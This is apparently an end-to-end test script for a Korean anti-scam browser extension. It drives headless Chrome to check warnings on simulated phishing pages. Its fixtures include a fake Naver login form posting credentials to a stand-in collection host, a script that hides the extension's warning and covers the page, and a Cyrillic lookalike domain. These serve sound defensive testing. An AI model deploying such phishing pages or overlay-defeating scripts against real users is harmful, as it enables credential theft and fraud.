/**
 * 실제 크롬에 빌드한 확장을 올려 처음부터 끝까지 확인함 (사람이 크롬을 열지 않아도 됨)
 *
 *   1) VITE_E2E=1 npm run build  (.output/chrome-mv3, API 주소는 VITE_API_BASE 기본값 http://localhost:8000.
 *                                 VITE_E2E=1이면 시험용 장터 주소를 알아보는 빌드가 됨)
 *   2) cd ../backend; uv run uvicorn app.main:app --port 8000
 *   3) node scripts/e2e.mjs      (크롬 경로는 CHROME 환경 변수로 바꿀 수 있음)
 *
 * 크롬 137부터 --load-extension이 막혀서, 개발자 도구 프로토콜(CDP)의 Extensions.loadUnpacked로 올림
 * 확인하는 것:
 *   - 설치하면 안내 화면(welcome.html)이 열림
 *   - '내 AI 키' 설정 화면(options.html)이 열리고, 키가 없으면 '연결 안 됨'으로 보임
 *   - 가짜 도메인(naevr-login.localhost: *.localhost는 이 컴퓨터로 연결됨)에 들어가면 경고창이 뜸
 *   - 키릴 문자로 흉내 낸 도메인(xn--kkobank-2fgb.localhost)에서도 경고창이 뜸
 *   - '가짜 로그인 화면 찾기'가 꺼져 있으면 주소가 멀쩡한 가짜 로그인 화면에 조용하고, 켜면 경고창이 뜸
 *   - 팝업에 사칭 메시지를 넣고 검사하면 서버 판정이 '주의' 이상으로 나옴
 *   - 사진·녹음·파일 검사: 글을 읽고, 누르기 전에는 보내지 않고, 녹음은 내려받기 전에 물음
 *   - 중고거래 게시글(시험용 장터 listing.localhost)에 "이 거래 검사" 버튼이 뜨고, 누르면 결과 창이 뜸
 *   - 검사들이 검사 기록에 남음 (URL은 호스트만)
 */
import { spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { readFileSync, createReadStream, existsSync, mkdtempSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

const CHROME =
  process.env.CHROME ??
  {
    win32: 'C:/Program Files/Google/Chrome/Application/chrome.exe',
    darwin: '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  }[process.platform] ??
  'google-chrome';
const API = process.env.API_BASE ?? 'http://localhost:8000';
// 팝업에 넣을 메시지. 화면 확인용으로 바꿔 넣을 수 있음 (판정이 '주의' 이상인 메시지여야 통과)
const POPUP_TEXT = process.env.E2E_POPUP_TEXT ?? '엄마 나 폰 고장나서 이 번호로 연락해 010-1234-5678 급하게 100만원만 보내줘';
const EXT = resolve('.output/chrome-mv3');
const PORT = 9333;
const PAGE_PORT = 8769;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const failures = [];
function check(name, ok, detail = '') {
  console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${detail ? ` (${detail})` : ''}`);
  if (!ok) failures.push(name);
}

// 중고거래 게시글처럼 생긴 페이지 (중고나라·당근처럼 schema.org 상품 정보를 넣음)
// 평범한 판매 글인데 AI 모델만 의심함. 번개장터처럼 상품 정보가 없고 글이 버튼보다 늦게 나옴
const LATE_LISTING = `<!doctype html><html lang="ko"><body><main>오늘의 추천 아이템 새 신발 5,000원 택배만 가능해요 카톡 아이디 sell0912 로 연락주세요</main><script>setTimeout(() => {
  document.querySelector('main').innerText = '미개봉 캐릭터 뱃지 일괄 78,000원 미개봉이라 개봉 후 알 수 있는 하자로 환불은 불가합니다 문의 없으실 경우 바로 안전결제 해주세요! 구매하기';
}, 4000)</script></body></html>`;
const LISTING = `<!doctype html><html lang="ko"><head>
<script type="application/ld+json">${JSON.stringify({
  '@context': 'https://schema.org',
  '@type': 'Product',
  name: '아이폰 16 프로 미개봉 급처',
  description: '지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요',
  offers: { '@type': 'Offer', price: '600000.0', priceCurrency: 'KRW' },
})}</script>
</head><body><main><h1>아이폰 16 프로 미개봉 급처</h1>
<p>지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요</p></main></body></html>`;

// 해킹된 꽃집 사이트에 심은 가짜 네이버 로그인 화면. 로그인 칸은 1초 뒤에 그림 (늦게 그리는 사이트 흉내)
const FAKE_LOGIN = `<!doctype html><html lang="ko"><head><title>네이버 : 로그인</title></head><body><script>
setTimeout(() => { document.body.innerHTML = '<form action="https://collect.example.top/x"><input name="id"><input type="password"></form>'; }, 1000);
</script></body></html>`;

/** 압축하지 않은 ZIP. 앱 설치 파일 흉내에 씀 */
function zip(name, data) {
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(name.length, 26);
  const dir = Buffer.alloc(46);
  dir.writeUInt32LE(0x02014b50, 0);
  dir.writeUInt32LE(data.length, 20);
  dir.writeUInt32LE(data.length, 24);
  dir.writeUInt16LE(name.length, 28);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(dir.length + name.length, 12);
  end.writeUInt32LE(local.length + name.length + data.length, 16);
  return Buffer.concat([local, Buffer.from(name), data, dir, Buffer.from(name), end]);
}

// 사진 검사용 '캡처': 문자 화면과 QR(https://naevr-login.localhost/, lib/ocr-text.test.ts와 같은 그림)
const QR_ROWS =
  '1fcfe7f 1046b41 175025d 174b65d 174ee5d 1047741 1fd557f 10900 1df0fc4 1f091c1 8c4947 131db12 1fe7bcb a0d1c9 10f50e7 ea2b12 1553bf8 1131b 1fd9b5b 105bf1b 175f9fa 1745b3c 1750d91 1056d1a 1fd5b23'.split(' ');
const qrRects = (rows) => rows.flatMap((row, r) =>
  [...parseInt(row, 16).toString(2).padStart(rows.length, '0')].map((b, c) => (b === '1' ? `<rect x="${c}" y="${r}" width="1" height="1"/>` : '')),
).join('');
const QR_RECTS = qrRects(QR_ROWS);
// 진짜 주소의 QR: https://naver.com
const REAL_QR =
  '1fc87f 104441 175e5d 174e5d 17485d 104041 1fd57f 1b00 1df6c4 15b371 56d97 143312 ef528 1173 1fdb17 105830 175f09 174b98 175bd5 105f12 1fd39b'.split(' ');
const CAPTURE = `<!doctype html><html lang="ko"><body style="margin:0;padding:24px;background:#b2c7d9;font:17px 'Malgun Gothic','Noto Sans CJK KR',sans-serif">
<div style="background:#fff;border-radius:10px;padding:12px;width:340px;line-height:1.5">[경찰청] 교통법규 위반 벌금 미납 고지 확인 https://police-fine.top 문의 010-1234-5678</div>
<svg width="198" height="198" viewBox="-4 -4 33 33" shape-rendering="crispEdges" style="background:#fff;margin-top:24px;display:block">${QR_RECTS}</svg></body></html>`;

// 자체 AI 모델 파일은 저장소에 없음: CI처럼 규칙만으로 띄운 서버면 E2E_RULES_ONLY=1
const RULES_ONLY = process.env.E2E_RULES_ONLY === '1';

// 녹음 받아쓰기는 모델(77MB)이 있을 때만 봄: E2E_SPEECH=<모델 폴더>;<녹음.wav>, 빌드는 VITE_MODEL_HOST=http://127.0.0.1:<PAGE_PORT>/
const [SPEECH_MODELS, SPEECH_WAV] = (process.env.E2E_SPEECH ?? '').split(';');

// 경고창을 방해하는 페이지: 화면을 덮는 창을 띄우고, 경고창을 숨기고, 화면을 다시 그리듯 한 번 지우고, 새 창으로 또 덮음
const HOSTILE = `<style>#scam-shield-root { display: none !important }</style>
<dialog id="ad" style="width:100vw;height:100vh;max-width:none;max-height:none">이벤트 당첨! 지금 로그인하세요</dialog>
<script>
  document.getElementById('ad').showModal();
  const wipe = setInterval(() => {
    const w = document.getElementById('scam-shield-root');
    if (w) { clearInterval(wipe); setTimeout(() => w.remove(), 300); setTimeout(cover, 1300); }
  }, 50);
  const cover = () => {
    const late = document.body.appendChild(document.getElementById('ad').cloneNode(false));
    late.removeAttribute('open'); late.textContent = '한 번 더!';
    late.showModal();
  };
</script>`;

const page = createServer((req, res) => {
  if (req.url?.startsWith('/onnx-community/')) {
    const file = SPEECH_MODELS && join(SPEECH_MODELS, req.url.split('?')[0].replace(/\/resolve\/[0-9a-f]+\//, '/'));
    const found = file && existsSync(file);
    res.writeHead(found ? 200 : 404, { 'Access-Control-Allow-Origin': '*', ...(found && { 'Content-Length': statSync(file).size }) });
    return found ? createReadStream(file).pipe(res) : res.end();
  }
  // 메일 사이트처럼 틀로 나뉘거나(frames) 보안 정책이 엄격한 페이지
  if (req.url?.startsWith('/strict')) {
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': "default-src 'none'; style-src 'none'; frame-src 'self'; require-trusted-types-for 'script'; trusted-types 'none'",
    });
    return res.end(
      req.url === '/strict/frames'
        ? '<!doctype html><html><head><title>메일</title></head><frameset cols="30%,70%"><frame src="/strict/a"><frame src="/strict/b"></frameset></html>'
        : '<!doctype html><html lang="ko"><body><p>엄마 나 폰 고장났어</p></body></html>',
    );
  }
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  if (req.url?.startsWith('/capture')) return res.end(CAPTURE);
  if (req.url === '/products/3') return res.end(LATE_LISTING);
  if (req.url?.startsWith('/products/')) return res.end(LISTING);
  if (req.url?.startsWith('/files/')) return res.end(FAKE_LOGIN + (req.url.includes('hostile') ? HOSTILE : ''));
  if (req.url?.startsWith('/hostile')) return res.end(`<!doctype html><html lang="ko"><body><h2>로그인</h2>${HOSTILE}</body></html>`);
  if (req.url?.startsWith('/copied/')) {
    const links = Array.from({ length: 12 }, (_, i) => `<a href="https://www.kbstar.com/m${i}">메뉴</a>`).join('');
    return res.end(`<!doctype html><html lang="ko"><head><title>로그인</title></head><body>${links}<form><input type="password"></form></body></html>`);
  }
  if (req.url?.startsWith('/member/')) return res.end(FAKE_LOGIN.replace('네이버 : 로그인', '우리동네 꽃집 - 로그인'));
  res.end('<!doctype html><html lang="ko"><body><h2>로그인</h2><input placeholder="아이디"></body></html>');
}).listen(PAGE_PORT, '127.0.0.1');

if (await fetch(`http://127.0.0.1:${PORT}/json/version`).then(() => true).catch(() => false)) {
  console.error(`포트 ${PORT}을 이미 다른 브라우저가 쓰고 있습니다. 그 브라우저를 닫고 다시 돌리세요.`);
  process.exit(2);
}

const profile = mkdtempSync(join(tmpdir(), 'scam-shield-e2e-'));
const chrome = spawn(CHROME, [
  '--headless=new',
  '--disable-gpu',
  `--remote-debugging-port=${PORT}`,
  '--enable-unsafe-extension-debugging',
  `--user-data-dir=${profile}`,
  '--window-size=1280,800',
  // GitHub Actions 우분투 러너는 크롬 샌드박스를 쓸 수 없음
  ...(process.env.CI ? ['--no-sandbox'] : []),
  'about:blank',
]);

try {
  // 출시용 빌드로 시험하면 시험 검사와 의견이 운영 서버로 감
  if (!readFileSync(join(EXT, 'manifest.json'), 'utf-8').includes(new URL(API).hostname))
    throw new Error(`시험용 빌드가 아닙니다. VITE_E2E=1 VITE_API_BASE=${API} 로 다시 빌드하세요`);
  let apiUp = false;
  for (let i = 0; i < 40 && !apiUp; i++) {
    apiUp = await fetch(`${API}/health`).then((r) => r.ok).catch(() => false);
    if (!apiUp) await sleep(500);
  }
  if (!apiUp) throw new Error(`API 서버(${API})가 응답하지 않습니다`);

  // CI 러너는 처음 뜰 때 10초 넘게 걸리기도 하므로 30초까지 기다림
  let version;
  for (let i = 0; i < 120 && !version?.webSocketDebuggerUrl; i++) {
    version = await fetch(`http://127.0.0.1:${PORT}/json/version`).then((r) => r.json()).catch(() => undefined);
    if (!version?.webSocketDebuggerUrl) await sleep(250);
  }
  if (!version?.webSocketDebuggerUrl) throw new Error(`브라우저가 30초 안에 뜨지 않았습니다: ${CHROME}`);
  const ws = new WebSocket(version.webSocketDebuggerUrl);
  await new Promise((r) => ws.addEventListener('open', r));
  let seq = 0;
  const waiting = new Map();
  ws.addEventListener('message', (e) => {
    const m = JSON.parse(e.data);
    if (m.id && waiting.has(m.id)) {
      waiting.get(m.id)(m);
      waiting.delete(m.id);
    }
  });
  const post = (method, params, sessionId) =>
    new Promise((r) => {
      const id = ++seq;
      waiting.set(id, r);
      ws.send(JSON.stringify({ id, method, params, sessionId }));
    });
  const send = async (method, params = {}, sessionId) => {
    // 뒤에 가려진 탭은 새로 그리지 않아 화면 찍기가 끝나지 않을 때가 있음
    if (method === 'Page.captureScreenshot') await post('Page.bringToFront', {}, sessionId);
    return post(method, params, sessionId);
  };
  const open = async (url) => {
    const { result } = await send('Target.createTarget', { url });
    const { result: a } = await send('Target.attachToTarget', { targetId: result.targetId, flatten: true });
    return a.sessionId;
  };
  // 화면 사진은 밝은 화면으로 찍음 (어두운 화면은 팝업 결과만 따로 찍음)
  const light = (session) =>
    send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'light' }] }, session);
  const evaluate = async (session, expression) =>
    (await send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true }, session)).result?.result
      ?.value;

  // 페이지 위 창은 닫힌 shadow DOM이라 개발자 도구 명령으로 버튼을 찾아 누름
  const pressInWindow = async (session, label) => {
    const { result } = await send('DOM.getDocument', { depth: -1, pierce: true }, session);
    const textOf = (n) => (n.nodeValue ?? '') + (n.children ?? []).map(textOf).join('');
    const find = (n) =>
      n.nodeName === 'BUTTON' && textOf(n) === label
        ? n
        : [...(n.children ?? []), ...(n.shadowRoots ?? [])].reduce((hit, c) => hit ?? find(c), undefined);
    const button = find(result.root);
    if (!button) return false;
    const { result: node } = await send('DOM.resolveNode', { backendNodeId: button.backendNodeId }, session);
    await send(
      'Runtime.callFunctionOn',
      { objectId: node.object.objectId, functionDeclaration: 'function () { this.click(); }' },
      session,
    );
    await sleep(300);
    return true;
  };
  /** 컴퓨터가 바쁘면 늦게 뜨므로 정해진 시간 대신 뜰 때까지(6초) 기다림 */
  const windowSoon = async (session) => {
    for (let i = 0; i < 20 && !(await windowOpen(session)); i++) await sleep(300);
    return windowOpen(session);
  };
  /** 페이지 위 창의 글. 닫힌 Shadow DOM이라 디버거로 읽음 */
  const windowText = async (session) => {
    const { result } = await send('DOM.getDocument', { depth: -1, pierce: true }, session);
    const out = [];
    const walk = (n, inside) => {
      if (n.nodeName === 'STYLE') return;
      if (inside && n.nodeValue?.trim()) out.push(n.nodeValue.trim());
      for (const c of n.children ?? []) walk(c, inside);
      for (const c of n.shadowRoots ?? []) walk(c, true);
    };
    walk(result.root, false);
    return out.join(' ');
  };
  // 조건이 맞을 때까지 기다리고 마지막 값을 돌려줌. PC가 바쁘면 정해 둔 시간으로는 모자람
  const until = async (read, good, tries = 40) => {
    let value = await read();
    for (let i = 0; i < tries && !good(value); i++) {
      await sleep(250);
      value = await read();
    }
    return value;
  };
  const windowOpen = (session) => evaluate(session, "!!document.getElementById('scam-shield-root')");

  const loaded = await send('Extensions.loadUnpacked', { path: EXT });
  const extId = loaded.result?.id;
  check('확장 올리기', Boolean(extId), loaded.error?.message);
  let welcome = false;
  for (let i = 0; i < 20 && !welcome; i++) {
    await sleep(500);
    const pages = (await send('Target.getTargets')).result.targetInfos.map((t) => t.url);
    welcome = pages.some((u) => u.endsWith('/welcome.html'));
  }
  check('설치 안내 화면이 열림', welcome);

  // 경고 미리 보기: 실제 경고와 같은 창이 뜨고, 버튼을 눌러도 닫히기만 함
  const howTo = await open(`chrome-extension://${extId}/welcome.html#guide`);
  const howToHead = await until(
    () => evaluate(howTo, "document.querySelector('h1')?.textContent + '|' + document.title + '|' + document.body.innerText.includes('확인했습니다')"),
    (v) => String(v).startsWith('Scam Shield'),
  );
  check('설정에서 연 사용법: 설치 인사와 확인 버튼이 없음', howToHead === 'Scam Shield 사용법|Scam Shield 사용법|false', howToHead);
  const guide = await open(`chrome-extension://${extId}/welcome.html`);
  await light(guide);
  await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 760, deviceScaleFactor: 1, mobile: false }, guide);
  await until(() => evaluate(guide, "!!document.querySelector('.sample button')"), Boolean);
  await send('Page.bringToFront', {}, guide);
  await evaluate(guide, "(() => { const b = document.querySelector('.sample button'); b.focus(); b.click(); })()");
  const sampleOpen = await until(() => windowOpen(guide), Boolean);
  if (process.env.E2E_SHOTS) {
    const s = await send('Page.captureScreenshot', { format: 'png' }, guide);
    writeFileSync('e2e-sample.png', Buffer.from(s.result.data, 'base64'));
  }
  await pressInWindow(guide, '이 사이트 믿기');
  const readSample = () => evaluate(
    guide,
    "chrome.storage.local.get('settings').then((r) => [!document.getElementById('scam-shield-root'), (r.settings?.allowlist ?? []).length === 0, document.activeElement === document.querySelector('.sample button')].join())",
  );
  const sampleAfter = await until(readSample, (v) => v === 'true,true,true', 12);
  check('경고 미리 보기: 버튼을 눌러도 닫히기만 하고 초점이 돌아옴', sampleOpen && sampleAfter === 'true,true,true', sampleAfter);
  if (process.env.E2E_SHOTS) {
    const w = await open(`chrome-extension://${extId}/welcome.html`);
    await light(w);
    await sleep(800);
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, w);
    const s = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, w);
    writeFileSync('e2e-welcome.png', Buffer.from(s.result.data, 'base64'));
    await send('Emulation.setDeviceMetricsOverride', { width: 420, height: 900, deviceScaleFactor: 1, mobile: false }, w);
    await sleep(200);
    const n = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, w);
    writeFileSync('e2e-welcome-narrow.png', Buffer.from(n.result.data, 'base64'));
  }

  // 피해 안내: 상황을 고르면 그 순서만 보이고, 주소로도 고를 수 있음
  const help = await open(`chrome-extension://${extId}/help.html#trade`);
  await sleep(700);
  const headings = () => evaluate(help, "[...document.querySelectorAll('.steps h3')].map((h) => h.textContent).join('|')");
  const forTrade = await headings();
  await evaluate(help, "document.querySelector('.situations button').click()");
  await sleep(200);
  const forMoney = await headings();
  check('피해 대처: 상황에 맞는 할 일', forTrade.startsWith('증거를') && forMoney.startsWith('지금 바로 지급정지'), forMoney);
  if (process.env.E2E_SHOTS) {
    await light(help);
    for (const [name, width] of [['help', 1000], ['help-narrow', 420]]) {
      await send('Emulation.setDeviceMetricsOverride', { width, height: 900, deviceScaleFactor: 1, mobile: false }, help);
      await sleep(200);
      const h = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, help);
      writeFileSync(`e2e-${name}.png`, Buffer.from(h.result.data, 'base64'));
    }
    // 어두운 화면 + 큰 글씨 + 좁은 창
    await evaluate(help, "document.body.classList.add('large'); [...document.querySelectorAll('.situations button')].at(-1).click()");
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, help);
    await sleep(200);
    const d = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, help);
    writeFileSync('e2e-help-dark.png', Buffer.from(d.result.data, 'base64'));
  }

  const options = await open(`chrome-extension://${extId}/options.html`);
  let optionsText = '';
  for (let i = 0; i < 20 && !optionsText.includes('연결 안 됨'); i++) {
    await sleep(300);
    optionsText = (await evaluate(options, 'document.body.innerText')) ?? '';
  }
  const otherModel = await evaluate(
    options,
    `(async () => {
      const wait = () => new Promise((r) => setTimeout(r, 200));
      const model = document.querySelector('#model');
      Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(model, 'gemini-x');
      model.dispatchEvent(new Event('input', { bubbles: true }));
      await wait();
      document.querySelector('input[value=groq]').click();
      await wait();
      const left = model.value;
      document.querySelector('input[value=gemini]').click();
      return left;
    })()`,
  );
  check('AI 서비스를 바꾸면 앞 서비스의 모델 이름이 남지 않음', otherModel === '', otherModel);
  check('내 AI 키 설정 화면', optionsText.includes('내 AI 키 연결') && optionsText.includes('연결 안 됨'));
  if (process.env.E2E_SHOTS) {
    await light(options);
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, options);
    const o = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, options);
    writeFileSync('e2e-options.png', Buffer.from(o.result.data, 'base64'));
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, options);
    await sleep(200);
    const od = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, options);
    writeFileSync('e2e-options-dark.png', Buffer.from(od.result.data, 'base64'));
  }

  const site = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  let warned = false;
  for (let i = 0; i < 20 && !warned; i++) {
    await sleep(500);
    warned = await evaluate(site, "!!document.getElementById('scam-shield-root')");
  }
  check('가짜 도메인에서 경고창', warned);
  await light(site);
  await sleep(400); // 경고창이 나타나는 효과(0.18초)가 끝난 뒤 찍음
  const shot = await send('Page.captureScreenshot', { format: 'png' }, site);
  writeFileSync('e2e-warning.png', Buffer.from(shot.result.data, 'base64'));

  // 키릴 문자로 흉내 낸 주소(kаkаobank, 'а'는 키릴). 크롬은 xn--로 바꿔서 확장에 넘김
  const lookalike = await open(`http://xn--kkobank-2fgb.localhost:${PAGE_PORT}/`);
  let warnedLookalike = false;
  for (let i = 0; i < 20 && !warnedLookalike; i++) {
    await sleep(500);
    warnedLookalike = await evaluate(lookalike, "!!document.getElementById('scam-shield-root')");
  }
  check('다른 나라 글자로 흉내 낸 도메인에서 경고창', warnedLookalike);

  const allowlist = () => evaluate(options, "chrome.storage.local.get('settings').then((r) => r.settings?.allowlist ?? [])");
  await pressInWindow(lookalike, '이 사이트 믿기');
  const asked = (await windowOpen(lookalike)) && (await allowlist()).length === 0;
  if (process.env.E2E_SHOTS) {
    await light(lookalike);
    await sleep(200);
    const c = await send('Page.captureScreenshot', { format: 'png' }, lookalike);
    writeFileSync('e2e-trust.png', Buffer.from(c.result.data, 'base64'));
  }
  const canceled = (await pressInWindow(lookalike, '취소')) && (await pressInWindow(lookalike, '이 사이트 믿기'));
  await pressInWindow(lookalike, '믿고 경고 끄기');
  const trusted = await until(async () => !(await windowOpen(lookalike)) && (await allowlist()).includes('xn--kkobank-2fgb.localhost'), Boolean, 12);
  check('사이트 믿기: 한 번 더 물어본 뒤 적용', asked && canceled && trusted, `${asked}|${canceled}|${trusted}`);

  // 서버 답이 늦게 와도, 먼저 뜬 창에서 누르던 확인 질문이 사라지지 않음
  {
    const sw = (await send('Target.getTargets')).result.targetInfos.find((t) => t.type === 'service_worker' && t.url.includes(extId));
    const { result: slowSw } = await send('Target.attachToTarget', { targetId: sw?.targetId, flatten: true });
    await evaluate(
      slowSw.sessionId,
      "self.realFetch = self.fetch; self.fetch = async (...x) => { if (String(x[0]?.url ?? x[0]).includes('check/url')) await new Promise((r) => setTimeout(r, 5000)); return self.realFetch(...x); }; 1",
    );
    const slowSite = await open(`http://naevr-shop.localhost:${PAGE_PORT}/`);
    await windowSoon(slowSite);
    const pressedEarly = await pressInWindow(slowSite, '이 사이트 믿기');
    await sleep(5000);
    const kept = await pressInWindow(slowSite, '취소');
    check('서버가 늦게 답해도 누르던 경고창이 바뀌지 않음', pressedEarly && kept, `${pressedEarly} ${kept}`);
    await evaluate(slowSw.sessionId, 'self.fetch = self.realFetch; 1');
    await send('Page.navigate', { url: 'about:blank' }, slowSite); // 아래의 방패 표시 수에 섞이지 않게
  }

  // 주소는 멀쩡한 사이트의 가짜 로그인 화면. 기본은 꺼짐이라 조용해야 함
  const warnedWithin = async (path, seconds) => {
    const s = await open(`http://flower-shop.localhost:${PAGE_PORT}${path}`);
    for (let i = 0; i < seconds * 2; i++) {
      await sleep(500);
      if (await evaluate(s, "!!document.getElementById('scam-shield-root')")) return s;
    }
    return null;
  };
  check('가짜 로그인 화면 찾기: 꺼져 있으면 조용함', !(await warnedWithin('/files/naver/login.html?t=secret', 8)));
  await evaluate(
    options,
    "chrome.storage.local.get('settings').then((r) => chrome.storage.local.set({ settings: { ...r.settings, pageCheck: true } }))",
  );
  const fakeLogin = await warnedWithin('/files/naver/login.html?t=secret', 12);
  check('가짜 로그인 화면 찾기: 켜면 경고창', Boolean(fakeLogin));
  const covered = () => evaluate(fakeLogin, "document.elementFromPoint(60, 20)?.id === 'scam-shield-root'");
  const badges = () =>
    evaluate(
      options,
      "chrome.tabs.query({}).then((tabs) => Promise.all(tabs.map((t) => chrome.action.getBadgeText({ tabId: t.id })))).then((b) => b.filter((x) => x === '!').length)",
    );
  // 서버가 느리면 '주의'가 먼저 뜨고 '높음'으로 바뀜
  let blocked = false;
  for (let i = 0; i < 40 && !blocked; i++) {
    blocked = await covered();
    if (!blocked) await sleep(250);
  }
  await send('Page.bringToFront', {}, fakeLogin);
  let inside = true;
  for (let i = 0; i < 8; i++) {
    for (const type of ['rawKeyDown', 'keyUp']) {
      await send('Input.dispatchKeyEvent', { type, key: 'Tab', code: 'Tab', windowsVirtualKeyCode: 9 }, fakeLogin);
    }
    inside &&= await evaluate(fakeLogin, "document.activeElement?.id === 'scam-shield-root'");
  }
  check('위험도 높은 사이트: 화면을 가려 입력을 막음', blocked && inside, `가림 ${blocked}, 초점 ${inside}`);
  if (process.env.E2E_SHOTS && fakeLogin) {
    await light(fakeLogin);
    await sleep(400);
    const f = await send('Page.captureScreenshot', { format: 'png' }, fakeLogin);
    writeFileSync('e2e-fake-login.png', Buffer.from(f.result.data, 'base64'));
  }
  await pressInWindow(fakeLogin, '위험을 알고 둘러보기');
  // 표시가 남아야 하는 탭은 둘: 이 화면과 naevr-login (믿기로 한 사이트는 지워짐)
  let marked = await badges();
  for (let i = 0; i < 12 && marked !== 2; i++) {
    await sleep(250); // 지워지는 데 조금 걸림
    marked = await badges();
  }
  if (marked !== 2)
    console.log('표시:', await evaluate(options, "chrome.tabs.query({}).then((tabs) => Promise.all(tabs.map(async (t) => `${t.url} ${await chrome.action.getBadgeText({ tabId: t.id })}`))).then((b) => b.join(' | '))"));
  check('계속 보기를 누르면 닫히고, 방패 아이콘에 표시가 남음', !(await windowOpen(fakeLogin)) && marked === 2, `표시 ${marked}개`);
  check('가짜 로그인 화면 찾기: 정상 로그인 화면은 조용함', !(await warnedWithin('/member/login', 8)));

  check('가짜 로그인 화면 찾기: 공식 화면을 베낀 화면에서 경고창', Boolean(await warnedWithin('/copied/login', 12)));

  // 중고거래 게시글: 오른쪽 아래 "이 거래 검사" 버튼을 누르면 결과 창이 뜸
  // 실제 장터 도메인을 이 컴퓨터로 돌리면 크롬이 막으므로, VITE_E2E=1 빌드에만 있는 시험용 장터 주소를 씀
  const listing = await open(`http://listing.localhost:${PAGE_PORT}/products/123456789`);
  let tradeButton = false;
  for (let i = 0; i < 20 && !tradeButton; i++) {
    await sleep(500);
    tradeButton = await evaluate(listing, "!!document.getElementById('scam-shield-trade')");
  }
  check('중고거래 게시글에 검사 버튼', tradeButton, tradeButton ? '' : await evaluate(listing, 'location.href + " | " + document.title'));
  await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false }, listing);
  for (const type of ['mousePressed', 'mouseReleased']) {
    // 버튼은 닫힌 shadow DOM 안에 있어 좌표로 누름 (오른쪽 16px, 숨기기 버튼 32px 왼쪽,
    // 바닥에서 88px 위: 장터의 '구매하기' 막대를 가리지 않게 올림, lib/ui.ts TRADE_STYLE)
    await send('Input.dispatchMouseEvent', { type, x: 1180, y: 800 - 88 - 18, button: 'left', clickCount: 1 }, listing);
  }
  let tradeResult = false;
  for (let i = 0; i < 30 && !tradeResult; i++) {
    await sleep(500);
    tradeResult = await evaluate(listing, "!!document.getElementById('scam-shield-root')");
  }
  check('버튼을 누르면 결과 창', tradeResult);
  if (process.env.E2E_SHOTS) {
    await light(listing);
    await sleep(400);
    const t = await send('Page.captureScreenshot', { format: 'png' }, listing);
    writeFileSync('e2e-trade.png', Buffer.from(t.result.data, 'base64'));
    // 낮은 화면에서 결과를 끝까지 내려도 판정과 닫기가 보이는지
    await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 400, deviceScaleFactor: 1, mobile: false }, listing);
    await send('Input.dispatchMouseEvent', { type: 'mouseWheel', x: 1100, y: 250, deltaX: 0, deltaY: 600 }, listing);
    await sleep(400);
    const low = await send('Page.captureScreenshot', { format: 'png' }, listing);
    writeFileSync('e2e-trade-scrolled.png', Buffer.from(low.result.data, 'base64'));
  }

  // 400%로 확대한 화면(320×180)에서도 휠로 결과 끝까지 내려갈 수 있음
  await send('Emulation.setDeviceMetricsOverride', { width: 320, height: 180, deviceScaleFactor: 1, mobile: false }, listing);
  let reached = '';
  for (let i = 0; i < 25 && !reached.startsWith('true,true'); i++) {
    await send('Input.dispatchMouseEvent', { type: 'mouseWheel', x: 150, y: 90, deltaX: 0, deltaY: 1500 }, listing);
    await sleep(300);
    const { result: tree } = await send('DOM.getDocument', { depth: -1, pierce: true }, listing);
    const bodyNode = (n) =>
      n.attributes?.some((v) => v.split(' ').includes('body')) && n.nodeName === 'DIV'
        ? n
        : [...(n.children ?? []), ...(n.shadowRoots ?? [])].reduce((hit, c) => hit ?? bodyNode(c), undefined);
    const found = bodyNode(tree.root);
    if (!found) continue;
    const { result: node } = await send('DOM.resolveNode', { backendNodeId: found.backendNodeId }, listing);
    const { result: out } = await send(
      'Runtime.callFunctionOn',
      {
        objectId: node.object.objectId,
        returnByValue: true,
        functionDeclaration:
          'function () { const w = this.parentElement; return [w.scrollTop > 100, this.lastElementChild.getBoundingClientRect().bottom <= innerHeight, w.scrollTop, w.scrollHeight].join(); }',
      },
      listing,
    );
    reached = out.result?.value ?? '';
  }
  check('아주 크게 확대해도 결과 끝까지 스크롤', reached.startsWith('true,true'), reached);
  await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false }, listing);

  // 결과 창에서 피해 대처 화면으로: 중고거래 순서가 먼저 보임. 먼저 뜬 '검사 중' 창이 결과로 바뀔 때까지 누름
  for (let i = 0; i < 30 && !(await pressInWindow(listing, '이미 돈이나 정보를 보냈어요')); i++) await sleep(300);
  let opened = [];
